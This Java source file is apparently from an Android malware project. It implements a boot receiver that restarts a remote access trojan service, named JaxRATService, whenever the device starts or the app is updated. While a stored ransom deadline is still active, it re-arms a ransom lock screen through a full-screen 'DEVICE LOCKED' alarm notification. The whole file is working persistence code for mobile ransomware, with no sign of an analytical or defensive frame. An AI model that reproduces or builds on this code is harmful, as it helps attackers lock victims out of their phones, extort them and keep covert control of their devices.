package com.ezax.agent;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import androidx.core.app.NotificationCompat;

public class BootReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || intent.getAction() == null) return;
        String action = intent.getAction();
        boolean boot = Intent.ACTION_BOOT_COMPLETED.equals(action)
                || "android.intent.action.QUICKBOOT_POWERON".equals(action)
                || "com.htc.intent.action.QUICKBOOT_POWERON".equals(action)
                || Intent.ACTION_MY_PACKAGE_REPLACED.equals(action);
        if (!boot) return;

        try {
            Intent serviceIntent = new Intent(context, JaxRATService.class);
            serviceIntent.putExtra("boot_start", true);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(serviceIntent);
            } else {
                context.startService(serviceIntent);
            }
        } catch (Exception e) { }

        try {
            SharedPreferences p = context.getSharedPreferences("JaxPrefs", Context.MODE_PRIVATE);
            if (p.getBoolean("ransom_active", false)) {
                long endTs = p.getLong("ransom_end_ts", 0);
                if (endTs > System.currentTimeMillis()) {
                    try {
                        Intent ri = new Intent(context, RansomLockActivity.class);
                        ri.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                        context.startActivity(ri);
                    } catch (Exception e) { }

                    try {
                        NotificationManager nm = (NotificationManager) context.getSystemService(Context.NOTIFICATION_SERVICE);
                        if (nm != null) {
                            String chId = "JaxRansom_Alert";
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                                NotificationChannel ch = new NotificationChannel(chId, "JXR Ransom Alert", NotificationManager.IMPORTANCE_HIGH);
                                nm.createNotificationChannel(ch);
                            }
                            Intent ai = new Intent(context, RansomLockActivity.class);
                            ai.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) flags |= PendingIntent.FLAG_IMMUTABLE;
                            PendingIntent pi = PendingIntent.getActivity(context, 999, ai, flags);
                            Notification n = new NotificationCompat.Builder(context, chId)
                                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                                    .setContentTitle("DEVICE LOCKED")
                                    .setContentText("Ransom lock re-armed")
                                    .setPriority(NotificationCompat.PRIORITY_MAX)
                                    .setCategory(NotificationCompat.CATEGORY_ALARM)
                                    .setFullScreenIntent(pi, true)
                                    .setAutoCancel(false)
                                    .build();
                            nm.notify(999, n);
                        }
                    } catch (Exception e) { }
                }
            }
        } catch (Exception e) { }
    }
}
